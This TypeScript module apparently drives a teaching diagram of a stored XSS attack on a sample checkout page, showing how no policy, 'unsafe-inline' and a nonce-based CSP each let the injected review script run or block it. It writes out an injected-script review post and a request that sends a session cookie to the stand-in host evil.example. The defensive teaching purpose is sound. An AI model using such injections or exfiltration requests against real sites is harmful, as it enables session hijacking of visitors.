// The attack the introduction describes, step by step: an unescaped review on the sample
// checkout page carries an inline script. Verdicts and reports come from the engine.

import type { Resource } from "./evaluate";
import { checkPage } from "./page";
import type { Outcome, PageCheck } from "./page";
import { getDirective, parsePolicy } from "./policy";
import type { Policy } from "./policy";
import { NONCE, PAGE_URL, RESOURCES } from "./sample";

/** How many characters of a nonce the diagram keeps. */
export const SHORT_NONCE_LENGTH = 6;
const shorten = (value: string) => `${value.slice(0, SHORT_NONCE_LENGTH)}…`;

function inlineSample(id: string): Resource & { content: string; sha256: string } {
  const found = RESOURCES.find((r) => r.id === id);
  if (!found?.content || !found.sha256) throw new Error(`No inline sample resource ${id}`);
  return { ...found, content: found.content, sha256: found.sha256 };
}

/** The shop's own inline script. It carries the nonce only when the policy uses one. */
export const OWN_SCRIPT = inlineSample("config");
/** The script an attacker posted in a product review, which the shop shows without escaping. */
export const INJECTED_SCRIPT = inlineSample("xss-inline");

export const INJECTED_SCRIPT_TAG = `<script>${INJECTED_SCRIPT.content}</script>`;
export const REPORT_PATH = "/csp-reports";
const PAGE_PATH = new URL(PAGE_URL).pathname;
const POST_REVIEW = `POST /products/42/reviews\n\ntext=Great fit! ${INJECTED_SCRIPT_TAG}`;
const EXFIL_REQUEST = "GET https://evil.example/c?sid=9f2c…";

export interface AttackPolicy {
  id: "none" | "unsafe-inline" | "nonce";
  label: string;
  /** The Content-Security-Policy header value, or null when the response has no such header. */
  header: string | null;
  /** Whether the server puts the nonce on its own script tags. */
  usesNonce: boolean;
  /** Why the shop's own script runs under this policy. */
  ownScriptWhy: string;
  /** Why the review's script runs or is blocked under this policy. */
  why: string;
}

export const ATTACK_POLICIES: AttackPolicy[] = [
  {
    id: "none",
    label: "No policy",
    header: null,
    usesNonce: false,
    ownScriptWhy: "No policy, so it runs.",
    why: "Without a policy the browser runs every script in the HTML. It cannot tell the review's script from the shop's own.",
  },
  {
    id: "unsafe-inline",
    label: "'unsafe-inline'",
    header: "script-src 'self' 'unsafe-inline'",
    usesNonce: false,
    ownScriptWhy: "'unsafe-inline' allows it, so it runs.",
    why: "'unsafe-inline' allows every inline script, so the review's script runs too. While 'unsafe-inline' is in effect, CSP does not stop inline XSS.",
  },
  {
    id: "nonce",
    label: "Nonce policy",
    header: `script-src 'nonce-${NONCE}'; report-uri ${REPORT_PATH}`,
    usesNonce: true,
    ownScriptWhy: "Its nonce attribute matches the nonce in the header, so it runs.",
    why: "The server puts a fresh random nonce in the header and on its own script tags. The review's script has no nonce attribute, and the attacker cannot guess the nonce in a visitor's response, so the browser blocks the review's script.",
  },
];

/** The lanes of the sequence diagram, left to right, and each lane's index. */
export const LANE_NAMES = ["Attacker", "shop.example", "Browser", "evil.example"] as const;
export const LANE_INDEX = { attacker: 0, shop: 1, browser: 2, evil: 3 } as const;
export type LaneIndex = (typeof LANE_INDEX)[keyof typeof LANE_INDEX];

export interface Step {
  from: LaneIndex;
  to: LaneIndex;
  label: string;
  detail: string;
  /** Whether the browser runs or blocks a script, on a step that runs one. */
  outcome?: Outcome;
  /** The violation report the browser sends. */
  isReport?: boolean;
}

/** The shop's own script as the server writes it under this policy. */
function ownScriptFor(policy: AttackPolicy): Resource {
  return policy.usesNonce ? OWN_SCRIPT : { ...OWN_SCRIPT, nonce: undefined };
}

function ownScriptTag(policy: AttackPolicy): string {
  const nonceAttribute = policy.usesNonce ? ` nonce="${shorten(NONCE)}"` : "";
  return `<script${nonceAttribute}>${OWN_SCRIPT.content}</script>`;
}

/** The header with the nonce cut short, for display. */
function shortHeader(header: string): string {
  return header.replace(NONCE, shorten(NONCE));
}

/**
 * Chromium's console message for a blocked inline script. It quotes the directive that
 * decided, as written in the policy. An e2e test pins the wording against Chromium.
 */
function consoleMessage(check: PageCheck, parsed: Policy): string {
  const directive = check.verdict.governing && getDirective(parsed, check.verdict.governing);
  const written = directive ? [directive.name, ...directive.value].join(" ") : "";
  return `Executing inline script violates the following Content Security Policy directive '${written}'. Either the 'unsafe-inline' keyword, a hash ('sha256-${INJECTED_SCRIPT.sha256}'), or a nonce ('nonce-...') is required to enable inline execution. The action has been blocked.`;
}

/** What follows the review's script: the request the attacker receives, the report, or nothing. */
function trailingStep(isBlocked: boolean, reportBody: string | null): Step | null {
  if (!isBlocked)
    return {
      from: LANE_INDEX.browser,
      to: LANE_INDEX.evil,
      label: "GET evil.example/c?sid=…",
      detail: `${EXFIL_REQUEST}\n\nIn this example the shop's session cookie sid is not HttpOnly, so the script can read it, and the attacker can now act as the visitor. An HttpOnly cookie would be missing from this request, but the script could still send requests to the shop as the visitor.`,
    };
  if (reportBody)
    return {
      from: LANE_INDEX.browser,
      to: LANE_INDEX.shop,
      label: "POST report",
      detail: `POST ${REPORT_PATH}\nContent-Type: application/csp-report\n\n${reportBody}\n\nNo request reaches evil.example.`,
      isReport: true,
    };
  return null;
}

export function stepsFor(policy: AttackPolicy): Step[] {
  const parsed = parsePolicy(policy.header ?? "");
  const [own, injected] = checkPage([ownScriptFor(policy), INJECTED_SCRIPT], parsed, {
    pageUrl: PAGE_URL,
    delivery: "header",
    disposition: "enforce",
  });
  const isBlocked = injected.outcome === "blocked";
  const reportBody = injected.report?.sent
    ? JSON.stringify(injected.report.request.body, null, 2)
    : null;
  const header = policy.header ? `\nContent-Security-Policy: ${shortHeader(policy.header)}` : "";
  const trailing = trailingStep(isBlocked, reportBody);
  return [
    {
      from: LANE_INDEX.attacker,
      to: LANE_INDEX.shop,
      label: "POST review",
      detail: `${POST_REVIEW}\n\nThe shop stores the review and later shows it without escaping.`,
    },
    {
      from: LANE_INDEX.browser,
      to: LANE_INDEX.shop,
      label: `GET ${PAGE_PATH}`,
      detail: `GET ${PAGE_PATH}\n\nA visitor opens the checkout page, which shows reviews of the products in the cart.`,
    },
    {
      from: LANE_INDEX.shop,
      to: LANE_INDEX.browser,
      label: "200 OK + review",
      detail: `HTTP/1.1 200 OK${header}\n\n${ownScriptTag(policy)}\n…\n${INJECTED_SCRIPT_TAG}`,
    },
    {
      from: LANE_INDEX.browser,
      to: LANE_INDEX.browser,
      label: "Shop's script",
      detail: policy.ownScriptWhy,
      outcome: own.outcome,
    },
    {
      from: LANE_INDEX.browser,
      to: LANE_INDEX.browser,
      label: "Review's script",
      detail: isBlocked
        ? `${policy.why}\n\nConsole:\n${consoleMessage(injected, parsed)}`
        : policy.why,
      outcome: injected.outcome,
    },
    ...(trailing ? [trailing] : []),
  ];
}
